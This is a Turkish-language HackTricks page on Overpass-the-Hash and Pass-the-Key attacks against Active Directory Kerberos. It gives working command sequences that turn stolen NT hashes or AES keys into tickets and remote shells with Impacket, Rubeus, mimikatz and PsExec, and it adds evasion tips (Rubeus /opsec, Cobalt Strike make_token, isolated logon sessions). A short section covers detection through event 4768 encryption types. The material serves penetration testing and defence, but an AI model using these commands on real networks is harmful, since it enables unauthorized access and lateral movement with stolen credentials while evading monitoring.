# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Pass the Hash/Pass the Key üzerine

{{#include ../../banners/hacktricks-training.md}}


## Overpass the Hash/Pass the Key (PTK)

**Overpass the Hash/Pass the Key (PTK)** saldırısı, geleneksel NTLM protokolünün kısıtlandığı ve Kerberos kimlik doğrulamasının öncelikli olduğu ortamlar için tasarlanmıştır. Bu saldırı, bir kullanıcının NTLM özeti veya AES anahtarlarını kullanarak Kerberos biletleri talep eder ve ağ içindeki kaynaklara yetkisiz erişim sağlar.

Kesin konuşmak gerekirse:

- **Over-Pass-the-Hash** genellikle **NT özetini** , **RC4-HMAC** Kerberos anahtarı aracılığıyla Kerberos TGT'sine dönüştürmek anlamına gelir.
- **Pass-the-Key** , **AES128/AES256** gibi bir Kerberos anahtarına zaten sahip olduğunuz ve bu anahtarla doğrudan TGT talep ettiğiniz daha genel sürümdür.

Bu fark, güvenliği sıkılaştırılmış ortamlarda önemlidir: **RC4 devre dışı bırakılmışsa** veya artık KDC tarafından varsayılan kabul edilmiyorsa, **tek başına NT özeti yeterli değildir** ve bir **AES anahtarına** (veya bu anahtarı türetmek için açık metin parolaya) ihtiyacınız vardır.

Bu saldırıyı gerçekleştirmek için ilk adım, hedef kullanıcının hesabına ait NTLM özetini veya parolasını ele geçirmektir. Bu bilgiyi elde ettikten sonra hesap için bir Bilet Verme Bileti (TGT) alınabilir; böylece saldırgan, kullanıcının izinlerinin bulunduğu hizmetlere veya makinelere erişebilir.

İşlem aşağıdaki komutlarla başlatılabilir:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

AES256 gerektiren senaryolarda `-aesKey [AES key]` seçeneği kullanılabilir:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py`, ayrıca `-service <SPN>` ile **AS-REQ üzerinden doğrudan bir hizmet bileti talep etmeyi** destekler. Bu, fazladan bir TGS-REQ göndermeden belirli bir SPN için bilet istediğinizde kullanışlı olabilir:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Ayrıca elde edilen bilet, `smbexec.py` veya `wmiexec.py` dahil olmak üzere çeşitli araçlarla kullanılabilir ve saldırının kapsamını genişletebilir.

_PyAsn1Error_ veya _KDC cannot find the name_ gibi sorunlar genellikle Impacket kitaplığını güncelleyerek ya da IP adresi yerine ana bilgisayar adını kullanarak çözülür; bu, Kerberos KDC ile uyumluluğu sağlar.

Rubeus.exe kullanan alternatif bir komut dizisi, bu tekniğin başka bir yönünü gösterir:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Bu yöntem, **Pass the Key** yaklaşımına benzer; kimlik doğrulama amacıyla bileti doğrudan ele geçirmeye ve kullanmaya odaklanır. Uygulamada:

- `Rubeus asktgt`, **ham Kerberos AS-REQ/AS-REP** isteğini kendisi gönderir ve `/luid` ile başka bir oturum açma oturumunu hedeflemek ya da `/createnetonly` ile ayrı bir oturum oluşturmak istemediğiniz sürece yönetici yetkileri **gerektirmez** .<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth`, kimlik bilgisi materyalini bir oturum açma oturumuna yamalar ve bu nedenle **LSASS'a müdahale eder**; bu işlem genellikle yerel yönetici veya `SYSTEM` yetkisi gerektirir ve EDR açısından daha fazla iz bırakır.

Mimikatz örnekleri:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Operasyonel güvenlik gerekliliklerine uymak ve AES256 kullanmak için aşağıdaki komut uygulanabilir:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` önemlidir; çünkü Rubeus tarafından oluşturulan trafik, yerel Windows Kerberos trafiğinden biraz farklıdır. Ayrıca `/opsec` seçeneğinin **AES256** trafiği için tasarlandığını unutmayın; RC4 ile kullanmak genellikle `/force` gerektirir ve bu da amacın büyük ölçüde boşa çıkmasına neden olur; çünkü modern etki alanlarında **RC4 kullanımı başlı başına güçlü bir göstergedir**.

## <span class="translation-source-anchor" id="detection-notes"></span>Tespit notları

Her TGT talebi DC'de **`4768` olayını** oluşturur. Güncel Windows sürümlerinde bu olay, eski kaynaklarda belirtilenden daha kullanışlı alanlar içerir:

- `TicketEncryptionType`, verilen TGT için hangi şifreleme türünün kullanıldığını belirtir. Tipik değerler **RC4-HMAC** için `0x17`, **AES128** için `0x11` ve **AES256** için `0x12`’dir.<sup>[[3]](#references)</sup>
- Güncellenen olaylar ayrıca `SessionKeyEncryptionType`, `PreAuthEncryptionType` ve istemcinin bildirdiği şifreleme türlerini de sunar; bu da **gerçek RC4 bağımlılığını** kafa karıştırıcı eski varsayılanlardan ayırt etmeye yardımcı olur.
- Modern bir ortamda `0x17` görmek, hesabın, ana bilgisayarın veya KDC geri dönüş yolunun hâlâ RC4’e izin verdiğine ve bu nedenle NT hash tabanlı Over-Pass-the-Hash kullanımına daha elverişli olduğuna dair iyi bir ipucudur.

Microsoft, Kasım 2022 Kerberos güvenlik sıkılaştırma güncellemelerinden bu yana varsayılan olarak RC4 kullanma davranışını aşamalı olarak azaltıyor. Yayımlanmış güncel kılavuzda, **2026’nın 2. çeyreği sonuna kadar AD DC’ler için varsayılan kabul edilen şifreleme türü olarak RC4’ün kaldırılması** öneriliyor. Saldırgan bakış açısından bu, **AES ile Pass-the-Key** yönteminin giderek daha güvenilir bir yol hâline geldiği, klasik **yalnızca NT hash kullanan OpTH** yönteminin ise güvenliği sıkılaştırılmış ortamlarda daha sık başarısız olmaya devam edeceği anlamına gelir.<sup>[[3]](#references)</sup>

Kerberos şifreleme türleri ve ilgili biletleme davranışları hakkında daha fazla bilgi için şunlara göz atın:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Daha gizli sürüm

> [!WARNING]
> Her oturum açma oturumu aynı anda yalnızca bir etkin TGT’ye sahip olabilir; bu yüzden dikkatli olun.

1. Cobalt Strike’tan **`make_token`** ile yeni bir oturum açma oturumu oluşturun.
2. Ardından, mevcut oturumu etkilemeden yeni oturum açma oturumu için bir TGT oluşturmak üzere Rubeus’u kullanın.

Benzer bir yalıtımı Rubeus’un kendisinden de geçici bir **oturum açma türü 9** oturumuyla sağlayabilirsiniz:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Bu, geçerli oturum TGT’sinin üzerine yazılmasını önler ve genellikle bileti mevcut oturum açma oturumunuza aktarmaktan daha güvenlidir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Tarlogic - Kerberos (II): Kerberos’a nasıl saldırılır?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (GitHub deposu)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Kerberos’ta RC4 Kullanımını Algılama ve Giderme](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

